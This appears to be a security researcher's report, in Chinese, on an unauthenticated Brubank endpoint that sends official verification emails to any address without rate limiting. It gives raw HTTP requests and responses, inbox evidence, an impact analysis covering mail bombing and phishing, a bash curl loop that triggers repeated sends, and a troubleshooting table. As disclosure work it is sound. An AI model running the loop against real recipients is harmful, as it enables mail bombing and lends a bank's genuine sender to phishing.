# Brubank endpoint1 POST /startup?email= —— 未认证任意收件人邮件派发

## 结论
`POST https://endpoint1.<domain>/startup?email=<任意邮箱>` 无需任何认证/验证码/CSRF，
服务端即用官方模板（from: info@brubank.com, name: Brubank）异步向该地址投递一封
含真实 `confirm-email` 令牌链接的验证邮件。同一地址可重复触发，未见频率限制。

## 实测报文（2026-11-10 00:01–00:03 UTC）

### 1) 触发（无 body，参数在 query）
```
POST /startup?email=<自控邮箱> HTTP/2
Host: endpoint1.<domain>
User-Agent: <浏览器 UA>
(无 body)
```
```
HTTP/2 200
content-length: 0
strict-transport-security: max-age=31536000; includeSubDomains
vary: Origin
x-source: bb
x-azure-ref: 20261110T000121Z-...
x-cache: CONFIG_NOCACHE
accept-ranges: bytes
```

### 2) 收件箱取证（自建 mail.tm 邮箱）
```
from:    info@brubank.com  (name: Brubank)
subject: Verificá tu dirección de Correo Electrónico
createdAt: 2026-11-10T00:01:22+00:00
正文链接: https://<domain>/app/startup/confirm-email/<UUID>
```

### 3) 重复触发（同一地址，间隔 2.5 分钟）
```
POST /startup?email=<同一自控邮箱> HTTP/2   ->  HTTP/2 200  content-length: 0
收件箱新增第 2 封同主题邮件，createdAt 2026-11-10T00:03:46+00:00
```

### 4) 负对照：参数位置
```
POST /startup   (email 放 form 或 JSON body)
-> HTTP/2 400
{"errors":{"":[{"code":18,"message":"No podemos registrar ese e-mail. Por favor revisá si tuviste un error de tipeo","extra":{}}]}}
```
即：参数只从 query 绑定；body 传参 400 不是鉴权。

## 影响面
- 可重复向任意收件人派发官方品牌邮件 → 邮件轰炸 / 短期配额消耗。
- 发件人是真实 `info@brubank.com`、模板与链接均为真实业务产物 → 显著放大钓鱼投递的可信度
  （攻击者只需诱导点击，不依赖仿冒域）。
- 该邮箱无需是 Brubank 客户（实测地址非客户也照发）。
- **未**取得数据、会话或令牌；`confirm-email` UUID 发往受害者邮箱，攻击者不可读。

## 批量脚本（授权范围内使用，勿打真实客户）
```bash
TARGET=https://endpoint1.<domain>
for i in $(seq 1 3); do
  curl -sk --noproxy '*' -o /dev/null -w "%{http_code} %{size_download}\n" \
    -X POST "$TARGET/startup?email=<自控邮箱>"
  sleep 150
done
# 200 0 每次都出现 + 收件箱逐封新增 = 无频控成立
```

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 400 code18 | email 放在 body 里 / 未 URL 编码 / 邮箱格式被拒 |
| 200 但无邮件 | 进垃圾箱；目标按收件域灰名单；异步延迟 |
| 403 / 挑战页 | 前置 CDN/WAF 拦截（看 x-azure-ref），非接口不存在 |
| 想靠令牌接管账号 | 不可行：令牌只投递到受害者邮箱 |